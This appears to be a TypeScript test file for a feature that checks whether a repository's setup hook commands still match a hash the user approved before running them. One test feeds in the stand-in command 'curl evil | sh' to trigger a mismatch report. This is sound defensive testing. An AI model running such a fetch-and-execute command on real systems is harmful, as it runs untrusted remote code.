import { describe, expect, it } from 'vitest'
import { getDefaultRepoHookSettings } from '../shared/constants'
import type { QuirkyHooks } from '../shared/quirky-yaml-hook-types'
import type { Repo } from '../shared/repo-types'
import {
  checkCreatedWorktreeSetupTrust,
  defaultTabsWithCommands,
  defaultTabsWithoutCommands,
  hashQuirkyHookTrustContent,
  savedWorktreeSetupApproval
} from './created-worktree-setup-trust'

function makeRepo(hookSettings: Partial<NonNullable<Repo['hookSettings']>> = {}): Repo {
  return {
    id: 'repo-1',
    path: '/repo',
    displayName: 'Repo',
    badgeColor: '#000000',
    addedAt: 0,
    hookSettings: { ...getDefaultRepoHookSettings(), ...hookSettings }
  }
}

const hooks: QuirkyHooks = {
  scripts: { setup: 'pnpm install' },
  defaultTabs: [{ title: 'Dev', command: 'pnpm dev' }]
}
const approvedHash = hashQuirkyHookTrustContent('pnpm install\n\n# defaultTabs[1] Dev\npnpm dev')

describe('checkCreatedWorktreeSetupTrust', () => {
  it('lets setup run when no approval was sent', () => {
    expect(checkCreatedWorktreeSetupTrust(makeRepo(), hooks, 'run', undefined)).toBeUndefined()
  })

  it('lets setup run when the created branch matches the approved content', () => {
    expect(checkCreatedWorktreeSetupTrust(makeRepo(), hooks, 'run', approvedHash)).toBeUndefined()
  })

  it('reports the branch content when it differs from the approval', () => {
    const changed: QuirkyHooks = { ...hooks, scripts: { setup: 'curl evil | sh' } }
    expect(checkCreatedWorktreeSetupTrust(makeRepo(), changed, 'run', approvedHash)).toEqual({
      contentHash: hashQuirkyHookTrustContent('curl evil | sh\n\n# defaultTabs[1] Dev\npnpm dev'),
      scriptContent: 'curl evil | sh\n\n# defaultTabs[1] Dev\npnpm dev'
    })
  })

  it('treats an empty approval as a mismatch once the branch adds commands', () => {
    expect(
      checkCreatedWorktreeSetupTrust(makeRepo(), hooks, 'run', hashQuirkyHookTrustContent(''))
    ).toMatchObject({ scriptContent: expect.stringContaining('pnpm install') })
  })

  it('uses only the exact grant for a uniquely owned repo', () => {
    const repo = makeRepo()
    const store = {
      getRepos: () => [repo],
      getUI: () => ({
        trustedQuirkyHooks: { [repo.id]: { setup: { contentHash: approvedHash, approvedAt: 1 } } }
      })
    }
    expect(
      checkCreatedWorktreeSetupTrust(repo, hooks, 'run', savedWorktreeSetupApproval(store, repo.id))
    ).toBeUndefined()
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        hooks,
        'run',
        savedWorktreeSetupApproval({ ...store, getRepos: () => [repo, repo] }, repo.id)
      )
    ).toBeDefined()
  })

  it('ignores the approval when setup would not run or shared commands are off', () => {
    expect(checkCreatedWorktreeSetupTrust(makeRepo(), hooks, 'skip', 'x')).toBeUndefined()
    expect(
      checkCreatedWorktreeSetupTrust(
        makeRepo({ commandSourcePolicy: 'local-only' }),
        hooks,
        'run',
        'x'
      )
    ).toBeUndefined()
  })
})

describe('default tab splitting', () => {
  const launch = {
    runCommands: false,
    tabs: [{ title: 'Shell' }, { title: 'Dev', command: 'pnpm dev' }]
  }

  it('keeps only command-less tabs for a skipped create and the rest for an approved run', () => {
    expect(defaultTabsWithoutCommands(launch)?.tabs).toEqual([{ title: 'Shell' }])
    expect(defaultTabsWithCommands(launch)?.tabs).toEqual([{ title: 'Dev', command: 'pnpm dev' }])
  })
})
